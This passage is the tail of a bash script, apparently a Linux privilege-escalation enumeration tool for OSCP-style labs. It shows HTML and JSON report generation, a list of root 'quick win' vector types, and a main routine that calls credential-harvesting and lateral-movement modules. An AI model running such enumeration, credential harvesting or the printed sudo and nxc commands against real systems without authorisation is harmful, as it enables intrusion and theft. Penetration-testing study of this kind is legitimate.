h1{color:#00ffd5;text-align:center} h2{color:#00ffd5;border-bottom:1px solid #00ffd555;padding-bottom:5px}
.cards{display:flex;gap:14px;justify-content:center;margin:20px 0;flex-wrap:wrap}
.card{background:#1a1a2e;padding:15px 25px;border-radius:8px;text-align:center;border:1px solid #333;min-width:100px}
.card .n{font-size:28px;font-weight:bold} .crit{color:#ff4444} .high{color:#ff8800} .med{color:#44aa44}
table{width:100%;border-collapse:collapse;margin:10px 0}
th{background:#1a1a2e;color:#00ffd5;padding:8px;text-align:left;border:1px solid #333}
td{padding:8px;border:1px solid #333;vertical-align:top} tr:nth-child(even){background:#111122}
pre{margin:0;white-space:pre-wrap;font-size:11px;color:#9fffe8;background:#111122;padding:8px;border-radius:4px}
.qw{border:2px solid #ff4444;border-radius:8px;padding:16px;background:#ff44440a;margin:20px 0}
.qw h2{color:#ff4444;border-bottom-color:#ff4444}
.gaps{border:1px solid #ffaa00;border-radius:8px;padding:14px;background:#ffaa0008;margin:20px 0}
.gaps h2{color:#ffaa00;border-bottom-color:#ffaa00}
footer{text-align:center;color:#555;margin-top:30px}
</style></head><body>
HTMLEOF

    {
        printf '<h1>Hunt-PrivEsc v%s Report</h1>\n' "$(html_escape "$HP_VERSION")"
        printf '<p style="text-align:center;color:#888">%s | %s | %s | %ss</p>\n' \
            "$(html_escape "$host")" "$(html_escape "$user")" "$(html_escape "$scan_time")" "$dur_s"
        printf '<div class="cards">'
        printf '<div class="card"><div class="n crit">%s</div>CRITICAL</div>' "$CRIT_COUNT"
        printf '<div class="card"><div class="n high">%s</div>HIGH</div>' "$HIGH_COUNT"
        printf '<div class="card"><div class="n med">%s</div>MEDIUM</div>' "$MED_COUNT"
        printf '<div class="card"><div class="n">%s</div>LOW</div>' "$LOW_COUNT"
        printf '<div class="card"><div class="n">%s</div>SKIPPED</div>' "$SKIPPED_CHECKS"
        printf '</div>\n'

        # Quick Wins
        local finding kind target exploit
        local -a qw=()
        for finding in "${FINDINGS[@]}"; do [ -z "$finding" ] && continue; kind=$(hp_field "$finding" 3); hp_is_quickwin_kind "$kind" && qw+=("$finding"); done
        if [ ${#qw[@]} -gt 0 ]; then
            printf '<div class="qw"><h2>Quick Wins (&lt;5 min to root)</h2>\n'
            for finding in "${qw[@]}"; do
                kind=$(hp_field "$finding" 3); target=$(hp_field "$finding" 6); exploit=$(hp_field "$finding" 8)
                printf '<p><b>%s</b> — %s</p><pre>%s</pre>\n' "$(html_escape "$kind")" "$(html_escape "$target")" "$(html_escape "$(printf '%b' "$exploit")")"
            done
            printf '</div>\n'
        fi

        # Findings table
        printf '<h2>All Findings (Score DESC)</h2>\n<table><tr><th>#</th><th>Rank</th><th>Score</th><th>Kind</th><th>Target</th><th>Detail</th></tr>\n'
    } >> "$out"

    local pair idx rank score kind target why exploit detail rowno=0 bgColor
    while IFS= read -r pair; do
        [ -z "$pair" ] && continue; idx=$(printf '%s' "$pair" | cut -d'|' -f2)
        finding="${FINDINGS[$idx]}"; [ -z "$finding" ] && continue; rowno=$((rowno+1))
        rank=$(hp_field "$finding" 4); score=$(hp_field "$finding" 5)
        kind=$(hp_field "$finding" 3); target=$(hp_field "$finding" 6)
        why=$(hp_field "$finding" 7); exploit=$(hp_field "$finding" 8)
        # Build combined detail: WHY + EXPLOIT commands
        detail=""
        if [ -n "$why" ]; then
            detail="$(printf '%b' "$why")"
        fi
        if [ -n "$exploit" ]; then
            [ -n "$detail" ] && detail="${detail}"$'\n'"─────────────────────────────────"$'\n'
            detail="${detail}$(printf '%b' "$exploit")"
        fi
        case "$rank" in CRITICAL) bgColor='#ff4444';; HIGH) bgColor='#ff8800';; MEDIUM) bgColor='#44aa44';; *) bgColor='#666';; esac
        printf "<tr><td>%s</td><td style='background:%s;color:#fff;font-weight:bold'>%s</td><td>%s</td><td>%s</td><td>%s</td><td><pre>%s</pre></td></tr>\n" \
            "$rowno" "$bgColor" "$(html_escape "$rank")" "$(html_escape "$score")" "$(html_escape "$kind")" "$(html_escape "$target")" "$(html_escape "$detail")" >> "$out"
    done < <(get_sorted_findings)

    {
        printf '</table>\n'
        # Gaps
        if [ "${#GAPS[@]}" -gt 0 ]; then
            printf '<div class="gaps"><h2>Gaps / Skipped Checks (%s)</h2><ul>\n' "$SKIPPED_CHECKS"
            local gap; for gap in "${GAPS[@]}"; do [ -n "$gap" ] && printf '<li>%s</li>\n' "$(html_escape "$gap")"; done
            printf '</ul></div>\n'
        fi
        printf '<footer>Hunt-PrivEsc v%s | READ-ONLY OSCP enumeration | %s</footer>\n</body></html>\n' "$HP_VERSION" "$scan_time"
    } >> "$out"

    echo "  ${GRN}[+] HTML report:${RST} ${BLD}${out}${RST}"
}

# ==============================================================================
# JSON REPORT (v1.1 — with gaps)
# ==============================================================================
json_escape() { local s="$1"; s=${s//\\/\\\\}; s=${s//\"/\\\"}; s=${s//$'\t'/\\t}; s=${s//$'\r'/\\r}; s=${s//$'\n'/\\n}; printf '%s' "$s"; }

generate_json_report() {
    refresh_counts
    local out="${OUTPUT_FILE}.json"
    local host user scan_time dur_s
    host=$(hostname 2>/dev/null); user=$(whoami 2>/dev/null)
    scan_time=$(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null); dur_s="$SECONDS"

    {
        printf '{\n  "tool":"Hunt-PrivEsc","version":"%s","host":"%s","user":"%s","target_ip":"%s",\n' \
            "$(json_escape "$HP_VERSION")" "$(json_escape "$host")" "$(json_escape "$user")" "$(json_escape "$TARGET_IP")"
        printf '  "scan_time":"%s","duration_seconds":%s,\n' "$(json_escape "$scan_time")" "$dur_s"
        printf '  "summary":{"critical":%s,"high":%s,"medium":%s,"low":%s,"skipped":%s},\n' \
            "$CRIT_COUNT" "$HIGH_COUNT" "$MED_COUNT" "$LOW_COUNT" "$SKIPPED_CHECKS"
        printf '  "findings":[\n'
    } > "$out"

    local total=0 f; for f in "${FINDINGS[@]}"; do [ -n "$f" ] && total=$((total+1)); done
    local pair idx finding id pivot kind rank score target why exploit ts emitted=0 comma
    while IFS= read -r pair; do
        [ -z "$pair" ] && continue; idx=$(printf '%s' "$pair" | cut -d'|' -f2)
        finding="${FINDINGS[$idx]}"; [ -z "$finding" ] && continue
        emitted=$((emitted+1)); comma=","; [ "$emitted" -eq "$total" ] && comma=""
        id=$(hp_field "$finding" 1); pivot=$(hp_field "$finding" 2)
        kind=$(hp_field "$finding" 3); rank=$(hp_field "$finding" 4); score=$(hp_field "$finding" 5)
        target=$(hp_field "$finding" 6); why=$(hp_field "$finding" 7); exploit=$(hp_field "$finding" 8); ts=$(hp_field "$finding" 9)
        printf '    {"id":"%s","module":"%s","kind":"%s","rank":"%s","score":%s,"target":"%s","why":"%s","exploit_ref":"%s","timestamp":"%s"}%s\n' \
            "$(json_escape "$id")" "$(json_escape "$pivot")" "$(json_escape "$kind")" "$(json_escape "$rank")" "$score" \
            "$(json_escape "$target")" "$(json_escape "$(printf '%b' "$why")")" "$(json_escape "$(printf '%b' "$exploit")")" \
            "$(json_escape "$ts")" "$comma" >> "$out"
    done < <(get_sorted_findings)

    {
        printf '  ],\n  "gaps":[\n'
        local ng=0 gi=0 gap gcomma
        for gap in "${GAPS[@]}"; do [ -n "$gap" ] && ng=$((ng+1)); done
        for gap in "${GAPS[@]}"; do
            [ -z "$gap" ] && continue; gi=$((gi+1)); gcomma=","; [ "$gi" -eq "$ng" ] && gcomma=""
            printf '    {"reason":"%s"}%s\n' "$(json_escape "$gap")" "$gcomma"
        done
        printf '  ]\n}\n'
    } >> "$out"

    echo "  ${GRN}[+] JSON report:${RST} ${BLD}${out}${RST}"
}

# ==============================================================================
# MODULE RUNNER (gap-tracked)
# ==============================================================================
run_module() {
    local module="$1" fn="$2"
    if ! declare -F "$fn" >/dev/null 2>&1; then
        write_growl "${module}: ${fn}() not available — skipped"
        track_gap "${module}: ${fn} not available"
        return 1
    fi
    if ! check_budget; then
        write_growl "${module}: budget exceeded — skipped"
        track_gap "Budget exceeded before ${module}"
        return 1
    fi
    "$fn"
}

# ==============================================================================
# 4. QUICK-WIN KIND CLASSIFIER (quick-win classifier)
# ==============================================================================
hp_is_quickwin_kind() {
    case "$1" in
        # --- base v1.1 quick wins ---
        SUDO_NOPASSWD_GTFO|SUID_GTFO|WRITABLE_CRON_SCRIPT|DOCKER_SOCKET_WRITABLE|\
        DOCKER_GROUP|LXD_GROUP|NFS_NO_ROOT_SQUASH|SHADOW_READABLE|PASSWD_WRITABLE|\
        SUDO_ENV_LDPRELOAD|CAP_SETUID|WRITABLE_SERVICE|\
        SUDO_ALL_NOPASSWD|SUID_PKEXEC_PWNKIT|CRON_TAR_WILDCARD|CRON_FILE_WRITABLE|\
        WRITABLE_ETC_PASSWD|WRITABLE_ETC_SHADOW|WRITABLE_SUDOERS|SSHD_CONFIG_WRITABLE|\
        GROUP_DOCKER|GROUP_LXD) return 0 ;;

        # --- additional quick wins ---
        # module: sudo script analysis
        SUDO_SCRIPT_WRITABLE|SUDO_SCRIPT_PATH_HIJACK|SUDO_PYTHON_MODULE_HIJACK|\
        SUDO_FAIL2BAN_CHAIN) return 0 ;;
        # module: cron correlation
        CRON_CURL_HOSTS_HIJACK|CRON_GLOB_WRITABLE_DIR|CRON_PROJECT_WRITABLE) return 0 ;;
        # module: doas + SUID CVE versions
        DOAS_NOPASS_GTFO|SUID_CVE_SCREEN|SUID_CVE_ENLIGHTENMENT) return 0 ;;
        # module: library hijack / VNC / root mux
        ROOT_TMUX_HIDDEN|ROOT_SCREEN_ATTACHABLE) return 0 ;;

        # --- version-tagged CVE families ---
        KERNEL_CVE_*|SUDO_CVE_*) return 0 ;;
        *) return 1 ;;
    esac
}

# ==============================================================================
# 5. ENHANCED MAIN() FOR v1.2 — wires all new modules from expansion modules
# ==============================================================================
main() {
    parse_args "$@"
    setup_colors
    detect_target_ip

    GAPS=()
    SKIPPED_CHECKS=0
    SECONDS=0
    HP_START_TIME="$(date +%s)"

    show_banner
    check_tool_availability
    oscp_compliance_check
    show_cve_timeline
    show_attack_order

    # === PASS 1: Critical fast checks ===
    write_section "PASS 1: CRITICAL FAST CHECKS"
    run_module_safe "P1"   enum_system_info
    run_module_safe "P1H"  enum_kernel_hardening
    run_module_safe "P2"   enum_users_groups
    run_module_safe "P2G"  check_gshadow
    run_module_safe "P3"   enum_sudo_suid_caps
    run_module_safe "P3B"  enum_sudo_script_analysis
    run_module_safe "P3C"  enum_doas
    run_module_safe "P3D"  enum_suid_cve_versions
    run_module_safe "P4"   enum_cron_timers
    run_module_safe "P4B"  check_cron_dir_writable
    run_module_safe "P4C"  enum_cron_deep_analysis
    run_module_safe "P9"   enum_containers
    run_module_safe "P9S"  enum_snap_lxd_paths

    show_quickwins

    # === PASS 2: Deep enumeration ===
    if [ "$SKIP_PASS2" -eq 0 ]; then
        write_section "PASS 2: DEEP ENUMERATION"
        run_module_safe "P5"   enum_writable_files
        run_module_safe "P5O"  enum_critical_ownership
        run_module_safe "P6"   enum_network
        run_module_safe "P6S"  enum_sshd_config
        run_module_safe "P7"   enum_processes
        run_module_safe "P7B"  enum_vnc_x11_sessions
        run_module_safe "P7C"  enum_root_mux_attachable
        run_module_safe "P8"   enum_interesting_files
        run_module_safe "P8B"  enum_sensitive_metadata
        run_module_safe "P8C"  enum_credential_vaults
        run_module_safe "P10"  enum_shared_libraries
        run_module_safe "P10B" enum_interpreter_module_hijack
        run_module_safe "P11"  enum_nfs_mounts
        run_module_safe "P13"  enum_gcc_availability
        run_module_safe "P14"  enum_tmp_permissions
        run_module_safe "P15"  enum_webmin_detection
        run_module_safe "P16"  enum_adm_group
        run_module_safe "P17"  enum_apache_configs
        run_module_safe "P18"  enum_internal_ports
        run_module_safe "P19"  enum_full_capabilities
        run_module_safe "P20"  enum_privileged_groups
        run_module_safe "P21"  enum_history_files
        run_module_safe "P22"  enum_shadow_readable
        run_module_safe "P23"  enum_home_interesting_files
        run_module_safe "P24"  enum_proc_environ
        run_module_safe "P25"  enum_mail_spool
        run_module_safe "P26"  enum_writable_motd
        run_module_safe "P27"  enum_writable_etc_critical
        run_module_safe "P28"  enum_sudo_ldpreload
        run_module_safe "P29"  enum_needrestart_cve
        run_module_safe "P30"  enum_suid_library_hijack
        run_module_safe "P31"  enum_looney_tunables
        run_module_safe "P32"  enum_fstab_credentials
        run_module_safe "P33"  enum_process_cmdline_creds
        run_module_safe "P34"  enum_writable_apt_hooks
        run_module_safe "P35"  enum_fail2ban_abuse
        run_module_safe "P36"  enum_systemd_dropin_dirs
        run_module_safe "P37"  enum_mysql_root_udf
        run_module_safe "P38"  enum_pycache_writable
        run_module_safe "P39"  enum_7za_wildcard
        run_module_safe "P40"  enum_suid_path_hijack
        # --- Credential Extraction Modules (v1.8) ---
        run_module_safe "P41"  enum_browser_creds
        run_module_safe "P42"  enum_wifi_creds
        run_module_safe "P43"  enum_keyring_creds
        run_module_safe "P44"  enum_cloud_creds
        run_module_safe "P45"  enum_remote_desktop_creds
        run_module_safe "P46"  enum_devops_creds
        run_module_safe "P47"  enum_group_folders
        run_module_safe "P48"  enum_tokens_sessions
        run_module_safe "P49"  enum_database_creds
        run_module_safe "P50"  enum_sudo_bypass_cves
        run_module_safe "P51"  enum_cron_missing_lib
        run_module_safe "P52"  enum_packagekit_cve
        # --- PG Writeup Gap Modules (v1.9) ---
        run_module_safe "P54"  enum_chkrootkit_cve
        run_module_safe "P55"  enum_cron_path_hijack
        run_module_safe "P56"  enum_sudo_path_traversal
        run_module_safe "P57"  enum_sudo_python_import_hijack
        run_module_safe "P58"  enum_mail_creds_enhanced
    else
        write_growl "Pass 2 skipped (-skip2)"
        track_gap "PASS2: Deep enumeration skipped (-skip2)"
    fi

    # === Process Monitor (passes WATCH_SECONDS through run_module_safe) ===
    if [ "$WATCH_SECONDS" -gt 0 ] 2>/dev/null; then
        run_module_safe "P12" enum_process_monitor "$WATCH_SECONDS"
    fi

    # === Reports ===
    show_quickwins
    show_dashboard
    show_full_detail

    [ "$DO_HTML" -eq 1 ] && generate_html_report
    [ "$DO_JSON" -eq 1 ] && generate_json_report

    # === Final Summary ===
    refresh_counts

    write_section "SCAN COMPLETE"
    echo ""
    echo "  ${BLD}Host:${RST}     $(hostname 2>/dev/null)"
    echo "  ${BLD}User:${RST}     $(whoami 2>/dev/null)"
    echo "  ${BLD}Findings:${RST} ${RED}${CRIT_COUNT} CRITICAL${RST} / ${YEL}${HIGH_COUNT} HIGH${RST} / ${GRN}${MED_COUNT} MEDIUM${RST} / ${DIM}${LOW_COUNT} LOW${RST}"
    echo "  ${BLD}Duration:${RST} ${SECONDS}s"
    if [ "$BUDGET_EXCEEDED" -eq 1 ]; then
        echo "  ${BLD}Budget:${RST}   ${YEL}Time limit (${TOTAL_BUDGET}s) reached — some checks skipped${RST}"
    fi
    echo ""
    if [ "${#GAPS[@]}" -gt 0 ]; then
        show_gaps
    fi
    [ "$CRIT_COUNT" -gt 0 ] && write_bite "CRITICAL findings detected! Check dashboard above."

    # === RERUN TIP ===
    echo ""
    echo "  ${CYN}${BLD}TIP: GOT A PASSWORD? RE-RUN FOR MORE VECTORS${RST}"
    echo "    ${BLD}1)${RST} Check sudo rights:  ${GRN}echo 'PASSWORD' | sudo -S -l${RST}"
    echo "    ${BLD}2)${RST} Re-run this tool:   ${GRN}echo 'PASSWORD' | sudo -S ./$0${RST}"
    echo "    ${BLD}3)${RST} Switch user & run:  ${GRN}su - <user> -c './$0'${RST}"
    echo "    ${BLD}4)${RST} Lateral move:       ${GRN}nxc ssh TARGET -u USER -p 'PASSWORD'${RST}"
    echo ""
}

main "$@"
